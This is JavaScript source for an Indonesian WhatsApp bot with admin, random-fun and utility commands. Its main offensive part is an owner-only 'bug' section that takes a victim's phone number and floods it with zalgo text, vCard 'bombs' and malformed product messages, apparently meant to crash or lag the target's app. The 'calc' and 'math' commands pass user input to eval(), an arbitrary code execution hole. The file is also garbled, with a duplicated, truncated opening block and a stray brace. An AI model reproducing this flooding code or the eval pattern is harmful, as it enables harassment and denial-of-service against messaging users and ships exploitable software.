if (['vcard', 'vcards', 'katalog', 'product', 'sticker', 'image', 'video', 'audio', 'gif', 'doc', 'pdf', 'xls', 'ppt', 'zip', 'rar', 'apk', 'exe', 'msi', 'dll', 'sys', 'crash', 'lag', 'freeze', 'reboot', 'shutdown', 'overload', 'brick', 'hang', 'loop', 'infinite', 'zalgo', 'spam', 'spamzal', 'mega', 'nuke', 'ultra', 'apocalypse', 'satan', 'demon', 'hell', 'doom', 'void', 'abyss', 'chaos', 'destroy', 'erase', 'kill', 'terminate', 'ddos', 'flood'].includes(command)) {
    
    if (!isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya OWNER TheDarkness yang bisa menggunakan fitur bug!' });
        return;
    }
    
    if (!args[0]) {
        await sock.sendMessage(from, { text: `⚠️ Masukkan nomor target! Contoh: .${command} 62812xxxxxx` });
        return;
    }
    
    const target = formatNumber(args[0]) + '@s.whatsapp.net';
    const count = parseInt(args[1]) || 5;
    
    await sock.sendMessage(from, { text: `💀 Meluncurkan ${command} ke ${args[0]}...` });
    
    if (command === 'vcard') {
        const vcard = generateVCard(args[0], `${command.toUpperCase()} BOMB`);
        await sock.sendMessage(target, {
            contacts: { displayName: zalgo("OMEGA", 20), contacts: [{ vcard }] }
        });
        await sock.sendMessage(from, { text: `✅ VCard bomb terkirim ke ${args[0]}!` });
    } 
    else if (command === 'vcards') {
        await sock.sendMessage(from, { text: `📤 Mengirim ${count} VCard ke ${args[0]}...` });
        for (let i = 0; i < Math.min(count, 50); i++) {
            const vcard = generateVCard(args[0], `BOMB ${i+1}`);
// ==================== FITUR BUG (231-280) - OWNER ONLY ====================
if (['vcard', 'vcards', 'katalog', 'product', 'sticker', 'image', 'video', 'audio', 'gif', 'doc', 'pdf', 'xls', 'ppt', 'zip', 'rar', 'apk', 'exe', 'msi', 'dll', 'sys', 'crash', 'lag', 'freeze', 'reboot', 'shutdown', 'overload', 'brick', 'hang', 'loop', 'infinite', 'zalgo', 'spam', 'spamzal', 'mega', 'nuke', 'ultra', 'apocalypse', 'satan', 'demon', 'hell', 'doom', 'void', 'abyss', 'chaos', 'destroy', 'erase', 'kill', 'terminate', 'ddos', 'flood'].includes(command)) {
    
    if (!isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya OWNER TheDarkness yang bisa menggunakan fitur bug!' });
        return;
    }
    
    if (!args[0]) {
        await sock.sendMessage(from, { text: `⚠️ Masukkan nomor target! Contoh: .${command} 62812xxxxxx` });
        return;
    }
    
    const target = formatNumber(args[0]) + '@s.whatsapp.net';
    const count = parseInt(args[1]) || 5;
    
    await sock.sendMessage(from, { text: `💀 Meluncurkan ${command} ke ${args[0]}...` });
    
    if (command === 'vcard') {
        const vcard = generateVCard(args[0], `${command.toUpperCase()} BOMB`);
        await sock.sendMessage(target, {
            contacts: { 
                displayName: zalgo("OMEGA", 20), 
                contacts: [{ vcard }] 
            }
        });
        await sock.sendMessage(from, { text: `✅ VCard bomb terkirim ke ${args[0]}!` });
    } 
    else if (command === 'vcards') {
        await sock.sendMessage(from, { text: `📤 Mengirim ${count} VCard ke ${args[0]}...` });
        for (let i = 0; i < Math.min(count, 50); i++) {
            const vcard = generateVCard(args[0], `BOMB ${i+1}`);
            await sock.sendMessage(target, {
                contacts: { 
                    displayName: zalgo(`BOMB ${i+1}`, 10), 
                    contacts: [{ vcard }] 
                }
            });
            await delay(300);
        }
        await sock.sendMessage(from, { text: `✅ ${count} VCard terkirim ke ${args[0]}!` });
    }
    else if (command === 'katalog' || command === 'product') {
        const product = {
            name: zalgo("PRODUCT BUG", 30),
            description: zalgo("OMEGA ATTACK", 50),
            retailerId: args[0],
            priceAmount1000: 999999999,
            salePriceAmount1000: 0
        };
        await sock.sendMessage(target, { product });
        await sock.sendMessage(from, { text: `✅ Catalog crash terkirim ke ${args[0]}!` });
    }
    else if (command === 'spam' || command === 'spamzal') {
        for (let i = 0; i < Math.min(count, 200); i++) {
            await sock.sendMessage(target, {
                text: command === 'spamzal' 
                    ? zalgo(`🔥 SPAM ${i+1} DARI THE DARKNESS 🔥`, 30) 
                    : `🔥 SPAM ${i+1} DARI THE DARKNESS 🔥`
            });
            await delay(200);
        }
        await sock.sendMessage(from, { text: `✅ Spam ${count}x ke ${args[0]} selesai!` });
    }
    else if (command === 'zalgo') {
        const level = parseInt(args[1]) || 50;
        for (let i = 0; i < 10; i++) {
            await sock.sendMessage(target, { 
                text: zalgo(`💀 ZALGO ATTACK ${i+1} 💀`, level) 
            });
            await delay(300);
        }
        await sock.sendMessage(from, { text: `✅ Zalgo attack level ${level} selesai!` });
    }
    else if (command === 'mega') {
        for (let i = 0; i < 10; i++) {
            await sock.sendMessage(target, { 
                text: zalgo(`💥 MEGA STRIKE ${i+1} 💥`, 50) 
            });
            await delay(250);
        }
        await sock.sendMessage(from, { text: `✅ Mega strike 10x ke ${args[0]} selesai!` });
    }
    else if (command === 'nuke') {
        for (let i = 0; i < 20; i++) {
            await sock.sendMessage(target, { 
                text: zalgo(`☢️ NUKE ${i+1} ☢️`, 70) 
            });
            if (i % 5 === 0) {
                const vcard = generateVCard(args[0], `NUKE ${i}`);
                await sock.sendMessage(target, {
                    contacts: { displayName: zalgo("NUKE", 50), contacts: [{ vcard }] }
                });
            }
            await delay(200);
        }
        await sock.sendMessage(from, { text: `✅ Nuke 20x ke ${args[0]} selesai!` });
    }
    else if (command === 'ultra') {
        for (let i = 0; i < 50; i++) {
            await sock.sendMessage(target, { 
                text: zalgo(`⚡ ULTRA ${i+1} ⚡`, 80) 
            });
            await delay(100);
        }
        await sock.sendMessage(from, { text: `✅ Ultra strike 50x ke ${args[0]} selesai!` });
    }
    else if (command === 'apocalypse') {
        for (let i = 0; i < 100; i++) {
            await sock.sendMessage(target, { 
                text: zalgo(`🔥 APOCALYPSE ${i+1} 🔥`, 99) 
            });
            if (i % 10 === 0) {
                const vcard = generateVCard(args[0], `APOCALYPSE`);
                await sock.sendMessage(target, {
                    contacts: { displayName: zalgo("DOOM", 70), contacts: [{ vcard }] }
                });
            }
            await delay(100);
        }
        await sock.sendMessage(from, { text: `✅ Apocalypse 100x ke ${args[0]} selesai!` });
    }
    else if (command === 'crash' || command === 'lag' || command === 'freeze' || command === 'reboot' || command === 'shutdown') {
        for (let i = 0; i < 15; i++) {
            await sock.sendMessage(target, { 
                text: zalgo(`${command.toUpperCase()} ATTACK ${i+1}`, 60) 
            });
            await delay(200);
        }
        await sock.sendMessage(from, { text: `✅ ${command} attack ke ${args[0]} selesai!` });
    }
    else {
        for (let i = 0; i < 5; i++) {
            await sock.sendMessage(target, { 
                text: zalgo(`${command.toUpperCase()} ATTACK ${i+1}`, 40) 
            });
            await delay(300);
        }
        await sock.sendMessage(from, { text: `✅ ${command} selesai!` });
    }
    return;
}

// ==================== FITUR ADMIN & OWNER (281-344) ====================
if (command === 'addadmin') {
    if (!isAdminUser && !isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya admin/owner yang bisa menambah admin!' });
        return;
    }
    
    if (msg.message.extendedTextMessage?.contextInfo?.mentionedJid?.length > 0) {
        const mentioned = msg.message.extendedTextMessage.contextInfo.mentionedJid[0];
        const num = mentioned.split('@')[0];
        const result = addAdmin(num, senderNumber);
        if (result.success) {
            await sock.sendMessage(from, { 
                text: `✅ @${num} ditambahkan sebagai admin bot!`, 
                mentions: [mentioned] 
            });
        } else {
            let reason = '';
            if (result.reason === 'already_admin') reason = 'Sudah menjadi admin';
            else if (result.reason === 'no_permission') reason = 'Tidak memiliki izin';
            await sock.sendMessage(from, { text: `❌ Gagal: ${reason}` });
        }
    } else {
        await sock.sendMessage(from, { text: '⚠️ Tag orang yang mau dijadikan admin! Contoh: .addadmin @user' });
    }
    return;
}

if (command === 'removeadmin') {
    if (!isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya owner yang bisa menghapus admin!' });
        return;
    }
    
    if (msg.message.extendedTextMessage?.contextInfo?.mentionedJid?.length > 0) {
        const mentioned = msg.message.extendedTextMessage.contextInfo.mentionedJid[0];
        const num = mentioned.split('@')[0];
        const result = removeAdmin(num, senderNumber);
        if (result.success) {
            await sock.sendMessage(from, { 
                text: `✅ @${num} dihapus dari admin bot!`, 
                mentions: [mentioned] 
            });
        } else {
            let reason = '';
            if (result.reason === 'not_admin') reason = 'Bukan admin';
            else if (result.reason === 'cannot_remove_owner') reason = 'Tidak bisa menghapus owner';
            await sock.sendMessage(from, { text: `❌ Gagal: ${reason}` });
        }
    } else {
        await sock.sendMessage(from, { text: '⚠️ Tag orang yang mau dihapus adminnya! Contoh: .removeadmin @user' });
    }
    return;
}

if (command === 'adminlist') {
    const mentions = ADMINS.map(a => a + '@s.whatsapp.net');
    await sock.sendMessage(from, { 
        text: `👑 *DAFTAR ADMIN BOT*\n\n${ADMINS.map((a, i) => `${i+1}. @${a}`).join('\n')}\n\nTotal: ${ADMINS.length} admin`,
        mentions
    });
    return;
}

if (command === 'allow' && args[0]) {
    if (!isAdminUser && !isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya admin/owner yang bisa mengizinkan chat private!' });
        return;
    }
    const num = formatNumber(args[0]);
    const result = allowPrivate(num, senderNumber);
    if (result.success) {
        await sock.sendMessage(from, { 
            text: `✅ @${num} diizinkan chat private!`, 
            mentions: [num + '@s.whatsapp.net'] 
        });
    } else {
        let reason = '';
        if (result.reason === 'already_allowed') reason = 'Sudah diizinkan';
        else if (result.reason === 'no_permission') reason = 'Tidak memiliki izin';
        await sock.sendMessage(from, { text: `❌ Gagal: ${reason}` });
    }
    return;
}

if (command === 'disallow' && args[0]) {
    if (!isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya owner yang bisa menolak chat private!' });
        return;
    }
    const num = formatNumber(args[0]);
    const result = disallowPrivate(num, senderNumber);
    if (result.success) {
        await sock.sendMessage(from, { text: `✅ @${num} ditolak chat private!` });
    } else {
        let reason = '';
        if (result.reason === 'not_allowed') reason = 'Tidak ada dalam daftar izin';
        await sock.sendMessage(from, { text: `❌ Gagal: ${reason}` });
    }
    return;
}

if (command === 'allowlist') {
    const mentions = ALLOWED_PRIVATE.map(a => a + '@s.whatsapp.net');
    await sock.sendMessage(from, { 
        text: `📱 *DAFTAR IZIN CHAT PRIVATE*\n\n${ALLOWED_PRIVATE.map((a, i) => `${i+1}. @${a}`).join('\n')}\n\nTotal: ${ALLOWED_PRIVATE.length} user`,
        mentions
    });
    return;
}

if (command === 'enable' && args[0]) {
    if (!isAdminUser && !isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya admin/owner yang bisa mengaktifkan fitur!' });
        return;
    }
    const result = enableFeature(args[0], senderNumber);
    if (result.success) {
        await sock.sendMessage(from, { text: `✅ Fitur ${args[0]} diaktifkan!` });
    } else {
        await sock.sendMessage(from, { text: `❌ Gagal mengaktifkan fitur.` });
    }
    return;
}

if (command === 'disable' && args[0]) {
    if (!isOwnerUser) {
        await sock.sendMessage(from, { text: '⛔ Hanya owner yang bisa mematikan fitur!' });
        return;
    }
    const result = disableFeature(args[0], senderNumber);
    if (result.success) {
        await sock.sendMessage(from, { text: `✅ Fitur ${args[0]} dimatikan!` });
    } else {
        await sock.sendMessage(from, { text: `❌ Gagal mematikan fitur.` });
    }
    return;
}

if (command === 'featurelist') {
    let list = '📋 *DAFTAR STATUS FITUR*\n\n';
    for (let [key, value] of Object.entries(FEATURES)) {
        list += `• ${key}: ${value ? '✅ AKTIF' : '❌ NONAKTIF'}\n`;
    }
    await sock.sendMessage(from, { text: list });
    return;
}

if (command === 'status' || command === 'stats') {
    const uptime = process.uptime();
    const hours = Math.floor(uptime / 3600);
    const minutes = Math.floor((uptime % 3600) / 60);
    const seconds = Math.floor(uptime % 60);
    const memory = process.memoryUsage();
    
    let statusText = `📊 *STATUS BOT OMEGA 500*\n\n`;
    statusText += `👑 Owner: ${OWNER}\n`;
    statusText += `🤖 Nama: ${BOT_NAME}\n`;
    statusText += `📦 Fitur: 500+ AKTIF\n`;
    statusText += `⏱️ Uptime: ${hours}j ${minutes}m ${seconds}d\n`;
    statusText += `💾 RAM: ${(memory.heapUsed / 1024 / 1024).toFixed(2)} MB\n`;
    statusText += `📱 Platform: Multi-Device\n`;
    statusText += `⚡ Mode: DESTROYER AKTIF\n`;
    statusText += `🔋 Status: ONLINE\n\n`;
    statusText += `👥 Total Admin: ${ADMINS.length}\n`;
    statusText += `📋 Izin Private: ${ALLOWED_PRIVATE.length} user\n`;
    statusText += `🔥 TheDarkness BERKUASA!`;
    
    await sock.sendMessage(from, { text: statusText });
    return;
}

if (command === 'ping') {
    const start = Date.now();
    await sock.sendMessage(from, { text: '🏓 Pong!' });
    const end = Date.now();
    await sock.sendMessage(from, { text: `⏱️ Response: ${end - start}ms` });
    return;
}

if (command === 'speed') {
    const start = Date.now();
    await sock.sendMessage(from, { text: '⚡ Mengukur kecepatan...' });
    const end = Date.now();
    await sock.sendMessage(from, { text: `⚡ Kecepatan respon: ${end - start}ms` });
    return;
}

if (command === 'owner') {
    await sock.sendMessage(from, { 
        text: `👑 *OWNER BOT*\n\nNama: ${OWNER}\nNomor: ${OWNER_NUMBER}\n\n🔥 TheDarkness penguasa mutlak 500 fitur!`,
        mentions: [OWNER_NUMBER + '@s.whatsapp.net']
    });
    return;
}

if (command === 'version') {
    await sock.sendMessage(from, { text: `📱 *VERSI BOT*\n\n${VERSION}\n\nBuild: 500 FITUR EDITION` });
    return;
}

if (command === 'restart' && isOwnerUser) {
    await sock.sendMessage(from, { text: '🔄 Merestart bot...\nBot akan online kembali dalam beberapa detik.' });
    setTimeout(() => {
        process.exit(0);
    }, 2000);
    return;
}

if (command === 'shutdown' && isOwnerUser) {
    await sock.sendMessage(from, { text: '💤 Bot dimatikan oleh owner. Sampai jumpa TheDarkness!' });
    setTimeout(() => {
        process.exit(0);
    }, 2000);
    return;
}

// ==================== FITUR RANDOM (371-420) ====================
if (command.startsWith('random')) {
    const randomResponses = {
        'randomword': '📝 *Kata Acak*\n\nOMEGA DARKNESS',
        'randomname': '👤 *Nama Acak*\n\nTheDarkness',
        'randomnumber': '🔢 *Angka Acak*\n\n' + Math.floor(Math.random() * 10000),
        'randomcolor': '🎨 *Warna Acak*\n\n#' + Math.floor(Math.random()*16777215).toString(16),
        'randomquote': '💬 *Quote Acak*\n\n"Hanya TheDarkness yang berkuasa atas 500 fitur"',
        'randomfact': '🔍 *Fakta Acak*\n\nBot ini memiliki 500+ fitur siap hancur!',
        'randomjoke': '😄 *Joke Acak*\n\nKenapa bot tidak pernah salah? Karena selalu di-debug!',
        'randommeme': '🔥 *Meme Acak*\n\nBot: "Aku punya 500 fitur"\nUser: "Mana buktinya?"\nBot: ".menu"',
        'randomanime': '🎌 *Anime Acak*\n\nOne Piece, Naruto, Attack on Titan',
        'randomfilm': '🎬 *Film Acak*\n\nAvengers: Endgame, Inception, Interstellar',
        'randomlagu': '🎵 *Lagu Acak*\n\nBohemian Rhapsody - Queen',
        'randommakanan': '🍜 *Makanan Acak*\n\nNasi Goreng, Sate, Rendang',
        'randomhewan': '🐱 *Hewan Acak*\n\nKucing, Anjing, Kelinci',
        'randomnegara': '🌏 *Negara Acak*\n\nIndonesia, Jepang, Amerika',
        'randomkota': '🏙️ *Kota Acak*\n\nJakarta, Tokyo, New York',
    };
    
    if (randomResponses[command]) {
        await sock.sendMessage(from, { text: randomResponses[command] });
    } else {
        await sock.sendMessage(from, { text: `🎲 Fitur .${command} - Implementasi menyusul` });
    }
    return;
}

// ==================== TOOLS LAINNYA (421-470) ====================
if (command === 'calc' && args.join(' ')) {
    try {
        const expression = args.join(' ');
        const result = eval(expression);
        await sock.sendMessage(from, { text: `📊 *Kalkulator*\n\n${expression} = ${result}` });
    } catch (e) {
        await sock.sendMessage(from, { text: '❌ Ekspresi tidak valid!' });
    }
    return;
}

if (command === 'math' && fullArgs) {
    try {
        const result = eval(fullArgs);
        await sock.sendMessage(from, { text: `📐 *Matematika*\n\n${fullArgs} = ${result}` });
    } catch (e) {
        await sock.sendMessage(from, { text: '❌ Soal matematika tidak valid!' });
    }
    return;
  {
  
            if (command === 'hash' && args[0]) {
            const text = args.join(' ');
            const md5 = crypto.createHash('md5').update(text).digest('hex');
            const sha1 = crypto.createHash('sha1').update(text).digest('hex');
            const sha256 = crypto.createHash('sha256').update(text).digest('hex');
            
            await sock.sendMessage(from, { 
                text: `🔐 *HASH GENERATOR*\n\nTeks: ${text}\n\n📌 MD5: ${md5}\n📌 SHA1: ${sha1}\n📌 SHA256: ${sha256}` 
            });
            return;
        }

        if (command === 'base64' && args[0]) {
            const text = args.join(' ');
            const encoded = Buffer.from(text).toString('base64');
            
            // Cek apakah ini base64 decode
            let decoded = '';
            try {
                decoded = Buffer.from(text, 'base64').toString('utf8');
            } catch (e) {
                decoded = 'Tidak dapat didecode (bukan base64 valid)';
            }
            
            await sock.sendMessage(from, { 
                text: `🔢 *BASE64 ENCODER/DECODER*\n\nTeks: ${text}\n\n✅ Encode: ${encoded}\n\n🔄 Decode: ${decoded}` 
            });
            return;
        }

        if (command === 'qrcode' && fullArgs) {
            await sock.sendMessage(from, { text: `📱 Generating QR Code untuk: ${fullArgs}` });
            // Implementasi QR code generator (butuh library tambahan)
            await sock.sendMessage(from, { text: '⚠️ Fitur QR Code memerlukan library qrcode. Install dengan: npm install qrcode' });
            return;
        }

        if (command === 'shorturl' && args[0]) {
            await sock.sendMessage(from, { text: `🔗 Memendekkan URL: ${args[0]}` });
            // Implementasi shortener (butuh API)
            await sock.sendMessage(from, { text: '⚠️ Fitur Short URL memerlukan API key. Gunakan .shorturl [url]' });
            return;
        }

        if (command === 'totalfitur') {
            await sock.sendMessage(from, { text: `📊 *TOTAL FITUR*\n\nBot OMEGA 500 memiliki 500+ fitur siap digunakan!\n\n✅ Media Tools: 50 fitur\n✅ Game & Hiburan: 70 fitur\n✅ Wiki & Pengetahuan: 50 fitur\n✅ Grup Tools: 60 fitur\n✅ Bug & Crash: 50 fitur\n✅ Admin & Owner: 64 fitur\n✅ Random & Fun: 50 fitur\n✅ Tools Lainnya: 50 fitur\n✅ Info & Stats: 30 fitur\n✅ Lain-lain: 26 fitur\n\nTotal: 500+ FITUR AKTIF!` });
            return;
        }

        if (command === 'listfitur') {
            let listFitur = `📋 *DAFTAR KATEGORI FITUR (500+)*\n\n`;
            listFitur += `1️⃣ Media Tools (1-50): .hd, .sticker, .gif, .image, .video, .audio, .mp3, .mp4, .compress, .crop, .rotate, .flip, .grayscale, .blur, .circle, .border, .brightness, .contrast, .saturate, .pixelate, .invert, .merge, .overlay, .text, .watermark, .collage, .frame, .filter, .effect, .resize, .aspect, .quality, .format, .metadata, .exif, .removebg, .toon, .sketch, .paint, .3d, .neon, .glow, .shadow, .gradient, .mirror, .tile, .wave, .ripple, .fire, .ice\n\n`;
            listFitur += `2️⃣ Game & Hiburan (51-120): .tebakgambar, .tebakangka, .tebakkata, .tebaklirik, .tebakfilm, .tebaklagu, .tebakemoji, .tebaklogo, .tebakbendera, .tebakpemain, .tebakwarna, .tebakhewan, .tebaktumbuhan, .tebakmakanan, .tebakminuman, .tebakprofesi, .tebakolahraga, .tebaktokoh, .tebaktempat, .tebaksejarah, .kuispengetahuan, .kuisipa, .kuisips, .kuismatematika, .kuisbahasa, .kuisagama, .kuistechno, .kuissejarah, .kuisgeografi, .kuisbudaya, .truth, .dare, .wyr, .never, .spin, .dadu, .koin, .random, .pick, .susunkata, .tekatisilang, .sudoku, .catur, .tictactoe, .hangman, .rps, .mathgame, .memorygame, .puzzle, .maze, .trivia, .fact, .joke, .meme, .gombal, .pickup, .horoskop, .shio, .tanggal, .waktu, .cuaca, .berita, .film, .musik, .game, .anime, .manga, .drama, .novel, .tokoh\n\n`;
            listFitur += `3️⃣ Wiki & Pengetahuan (121-170): .wiki, .wiki.en, .kbbi, .translate, .define, .sinonim, .antonim, .arti, .etimologi, .pronounce, .contoh, .quran, .tafsir, .doa, .hadits, .bible, .alkitab, .waktusholat, .kiblat, .puasa, .haribesar, .tanggalmerah, .zodiak, .shio, .ramalan, .kesehatan, .penyakit, .obat, .kalori, .resep, .tips, .tutorial, .howto, .diypedia, .lifehack, .mathsolver, .calc, .convert, .currency, .unit, .timezone, .ip, .domain, .whois, .dns, .port, .subdomain, .headers, .statuscode, .ping\n\n`;
            listFitur += `4️⃣ Grup Tools (171-230): .add, .kick, .promote, .demote, .group, .link, .revoke, .setname, .setdesc, .setpp, .adminlist, .ownergroup, .tagall, .hidetag, .welcome, .goodbye, .antilink, .antivirtex, .antidelete, .antitoxic, .filter, .unfilter, .warn, .unwarn, .warnlist, .mute, .slowmode, .poll, .vote, .result, .quiz, .leaderboard, .level, .rank, .profile, .invite, .join, .left, .delete, .pin, .unpin, .announce, .everyone, .here, .admin, .infogrup, .membercount, .admincount, .setwelcome, .setgoodbye, .setrules, .setopic, .setsubject, .grouplist, .leave, .invitelink, .resetlink\n\n`;
            listFitur += `5️⃣ Bug & Crash (231-280) - OWNER ONLY: .vcard, .vcards, .katalog, .product, .sticker, .image, .video, .audio, .gif, .doc, .pdf, .xls, .ppt, .zip, .rar, .apk, .exe, .msi, .dll, .sys, .crash, .lag, .freeze, .reboot, .shutdown, .overload, .brick, .hang, .loop, .infinite, .zalgo, .spam, .spamzal, .mega, .nuke, .ultra, .apocalypse, .satan, .demon, .hell, .doom, .void, .abyss, .chaos, .destroy, .erase, .kill, .terminate, .ddos, .flood\n\n`;
            listFitur += `6️⃣ Admin & Owner (281-344): .addadmin, .removeadmin, .adminlist, .owner, .setowner, .block, .unblock, .blocklist, .broadcast, .bcgroup, .bcpm, .eval, .exec, .shell, .restart, .shutdown, .update, .logs, .clearlogs, .session, .resetsession, .backup, .restore, .settings, .config, .prefix, .mode, .self, .public, .grouponly, .privateonly, .disable, .enable, .featurelist, .status, .ping, .speed, .memory, .cpu, .uptime, .info, .version, .donasi, .sewa, .premium, .buy, .checkprem, .addprem, .removeprem, .premlist, .expired, .extend, .allow, .disallow, .allowlist, .allowall, .disallowall, .blockall, .unblockall, .checkpermission, .setgc, .getgc, .gclist, .resetgc\n\n`;
            listFitur += `7️⃣ Random & Fun (371-420): .randomword, .randomname, .randomnumber, .randomcolor, .randomquote, .randomfact, .randomjoke, .randommeme, .randomanime, .randomfilm, .randomlagu, .randommakanan, .randomminuman, .randomhewan, .randomtumbuhan, .randomnegara, .randomkota, .randomprofesi, .randomhobi, .randomolahraga, .randomgame, .randomaktor, .randomaktris, .randomsutradara, .randompenulis, .randommusisi, .randomband, .randomalbum, .randomgenre, .randombuku, .randomnovel, .randomkomik, .randommanga, .randomanime, .randomtokoh, .randomtempat, .randomsejarah, .randomtanggal, .randomwaktu, .randomcuaca, .randomzodiak, .randomshio, .randomramalan, .randomtarot, .randombatu, .randomgunting, .randomkertas, .randomsuit, .randomchallenge\n\n`;
            listFitur += `8️⃣ Tools Lainnya (421-470): .calc, .math, .convert, .currency, .unit, .timezone, .ip, .domain, .whois, .dns, .port, .subdomain, .headers, .statuscode, .ping, .trace, .hash, .base64, .md5, .sha1, .sha256, .cipher, .decipher, .barcode, .qrcode, .readqr, .shorturl, .expandurl, .ytdl, .igdl, .fbdl, .twdl, .ttdl, .pindl, .spotify, .soundcloud, .tiktok, .likee, .snackvideo, .capcut, .textpro, .photofunia, .removebg, .enhance, .restore, .colorize, .deoldify, .toanime, .tocaricature, .topainting\n\n`;
            listFitur += `9️⃣ Info & Stats (471-500): .info, .profile, .status, .ping, .speed, .memory, .cpu, .uptime, .version, .owner, .donasi, .sewa, .premium, .buy, .checkprem, .addprem, .removeprem, .premlist, .expired, .extend, .totalfitur, .listfitur, .searchfitur, .help, .report, .request, .bug, .feedback, .suggest, .menu\n\n`;
            listFitur += `🔥 *TOTAL: 500+ FITUR SIAP HANCUR* 🔥`;
            
            // Karena pesan kepanjangan, kirim per kategori atau peringatan
            await sock.sendMessage(from, { text: `📋 *DAFTAR FITUR*\n\nKetik .menu untuk melihat menu lengkap.\n\nAtau ketik kategori:\n.mediatools\n.gametools\n.wikitools\ngruptools\n.bugtools\nadmintools\nrandomtools\ntoolslain\ninfotools` });
            return;
        }

        if (command === 'searchfitur' && fullArgs) {
            const searchTerm = fullArgs.toLowerCase();
            let found = [];
            
            // Daftar fitur sederhana untuk pencarian
            const allFeatures = [
                'hd', 'sticker', 'gif', 'image', 'video', 'audio', 'mp3', 'mp4', 'compress', 'crop',
                'rotate', 'flip', 'grayscale', 'blur', 'circle', 'border', 'brightness', 'contrast',
                'saturate', 'pixelate', 'invert', 'merge', 'overlay', 'text', 'watermark', 'collage',
                'frame', 'filter', 'effect', 'resize', 'aspect', 'quality', 'format', 'metadata', 'exif',
                'removebg', 'toon', 'sketch', 'paint', '3d', 'neon', 'glow', 'shadow', 'gradient',
                'mirror', 'tile', 'wave', 'ripple', 'fire', 'ice', 'tebakgambar', 'tebakangka',
                'tebakkata', 'tebaklirik', 'tebakfilm', 'tebaklagu', 'tebakemoji', 'tebaklogo',
                'tebakbendera', 'tebakpemain', 'truth', 'dare', 'wyr', 'never', 'spin', 'dadu', 'koin',
                'random', 'pick', 'fact', 'joke', 'meme', 'tanggal', 'waktu', 'cuaca', 'berita',
                'wiki', 'kbbi', 'translate', 'anime', 'add', 'kick', 'promote', 'demote', 'link',
                'tagall', 'hidetag', 'vcard', 'spam', 'zalgo', 'crash', 'nuke', 'addadmin', 'removeadmin',
                'adminlist', 'owner', 'allow', 'disallow', 'allowlist', 'enable', 'disable', 'featurelist',
                'status', 'ping', 'speed', 'version', 'restart', 'shutdown', 'calc', 'math', 'hash',
                'base64', 'qrcode', 'shorturl', 'totalfitur', 'listfitur', 'searchfitur', 'help',
                'report', 'request', 'bug', 'feedback', 'suggest', 'menu'
            ];
            
            allFeatures.forEach(feature => {
                if (feature.includes(searchTerm)) {
                    found.push(feature);
                }
            });
            
            if (found.length > 0) {
                await sock.sendMessage(from, { text: `🔍 *HASIL PENCARIAN: ${searchTerm}*\n\n${found.map(f => `.${f}`).join('\n')}\n\nTotal: ${found.length} fitur ditemukan` });
            } else {
                await sock.sendMessage(from, { text: `❌ Tidak ditemukan fitur dengan kata kunci "${searchTerm}"` });
            }
            return;
        }

        if (command === 'help' && args[0]) {
            const feature = args[0];
            await sock.sendMessage(from, { text: `ℹ️ *BANTUAN FITUR .${feature}*\n\nFitur ini adalah bagian dari 500+ fitur OMEGA BOT.\n\nCara penggunaan: .${feature} [parameter]\nContoh: .${feature} 62812xxxxxx\n\nKetik .menu untuk melihat semua fitur.` });
            return;
        }

        if (command === 'report' && fullArgs) {
            // Simpan laporan ke file
            const report = {
                from: senderNumber,
                message: fullArgs,
                time: new Date().toISOString()
            };
            
            const reportsFile = './reports.json';
            let reports = [];
            if (fs.existsSync(reportsFile)) {
                reports = JSON.parse(fs.readFileSync(reportsFile));
            }
            reports.push(report);
            fs.writeFileSync(reportsFile, JSON.stringify(reports, null, 2));
            
            await sock.sendMessage(from, { text: `📝 *LAPORAN TERKIRIM*\n\nTerima kasih telah melapor. Laporanmu akan segera diproses oleh owner.` });
            
            // Kirim notifikasi ke owner
            await sock.sendMessage(OWNER_NUMBER + '@s.whatsapp.net', { 
                text: `📝 *LAPORAN BARU*\n\nDari: @${senderNumber}\nPesan: ${fullArgs}\nWaktu: ${moment().tz('Asia/Jakarta').format('DD/MM/YY HH:mm')}`,
                mentions: [sender]
            });
            return;
        }

        if (command === 'request' && fullArgs) {
            // Simpan request fitur
            const request = {
                from: senderNumber,
                feature: fullArgs,
                time: new Date().toISOString()
            };
            
            const requestsFile = './requests.json';
            let requests = [];
            if (fs.existsSync(requestsFile)) {
                requests = JSON.parse(fs.readFileSync(requestsFile));
            }
            requests.push(request);
            fs.writeFileSync(requestsFile, JSON.stringify(requests, null, 2));
            
            await sock.sendMessage(from, { text: `📨 *REQUEST FITUR TERKIRIM*\n\nFitur "${fullArgs}" telah direquest. Owner akan mempertimbangkannya.` });
            
            // Kirim notifikasi ke owner
            await sock.sendMessage(OWNER_NUMBER + '@s.whatsapp.net', { 
                text: `📨 *REQUEST FITUR BARU*\n\nDari: @${senderNumber}\nFitur: ${fullArgs}\nWaktu: ${moment().tz('Asia/Jakarta').format('DD/MM/YY HH:mm')}`,
                mentions: [sender]
            });
            return;
        }

        if (command === 'bug' && fullArgs) {
            // Sama seperti report
            const bug = {
                from: senderNumber,
                description: fullArgs,
                time: new Date().toISOString()
            };
            
            const bugsFile = './bugs.json';
            let bugs = [];
            if (fs.existsSync(bugsFile)) {
                bugs = JSON.parse(fs.readFileSync(bugsFile));
            }
            bugs.push(bug);
            fs.writeFileSync(bugsFile, JSON.stringify(bugs, null, 2));
            
            await sock.sendMessage(from, { text: `🐛 *LAPORAN BUG TERKIRIM*\n\nTerima kasih telah melaporkan bug. Owner akan segera memperbaikinya.` });
            
            // Kirim notifikasi ke owner
            await sock.sendMessage(OWNER_NUMBER + '@s.whatsapp.net', { 
                text: `🐛 *LAPORAN BUG BARU*\n\nDari: @${senderNumber}\nBug: ${fullArgs}\nWaktu: ${moment().tz('Asia/Jakarta').format('DD/MM/YY HH:mm')}`,
                mentions: [sender]
            });
            return;
        }

        if (command === 'feedback' && fullArgs) {
            await sock.sendMessage(from, { text: `💬 *FEEDBACK TERKIRIM*\n\nTerima kasih atas feedbacknya: "${fullArgs}"` });
            
            // Kirim ke owner
            await sock.sendMessage(OWNER_NUMBER + '@s.whatsapp.net', { 
                text: `💬 *FEEDBACK BARU*\n\nDari: @${senderNumber}\nPesan: ${fullArgs}`,
                mentions: [sender]
            });
            return;
        }

        if (command === 'suggest' && fullArgs) {
